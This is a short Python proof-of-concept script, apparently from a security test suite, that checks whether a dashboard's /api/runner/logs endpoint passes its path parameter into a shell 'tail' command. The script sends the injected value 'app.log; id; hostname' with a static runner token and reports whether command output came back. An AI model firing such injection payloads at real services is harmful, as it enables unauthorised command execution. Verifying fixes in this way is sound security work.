"""PoC A03 (F-07): Injection - shell command injection in the build-log path.

`/api/runner/logs` interpolates the `path` parameter into a `tail` shell
command, so a runner-side caller can inject shell metacharacters and run
commands in the dashboard container. The hardened build allowlists the name
and reads the file in-process, so the payload is rejected with HTTP 400.
"""

from __future__ import annotations

import urllib.parse

import _poc

PAYLOAD = "app.log; id; hostname"


def main() -> None:
    _poc.banner("A03: request a build log with an injected command")
    query = urllib.parse.quote(PAYLOAD, safe="")
    status, body = _poc.call(
        "GET", f"{_poc.DASHBOARD}/api/runner/logs?path={query}",
        headers={"X-Runner-Token": _poc.STATIC_RUNNER_TOKEN},
    )
    print(f"payload: {PAYLOAD!r} -> HTTP {status}")
    output = body.get("log", "") if isinstance(body, dict) else str(body)
    print(f"response (first 300 chars):\n{output[:300]}")

    if "uid=" in output and "gid=" in output:
        _poc.succeed("injected command executed in the runner-facing endpoint")
    _poc.blocked("no command output; the log path was rejected or read safely")


if __name__ == "__main__":
    main()
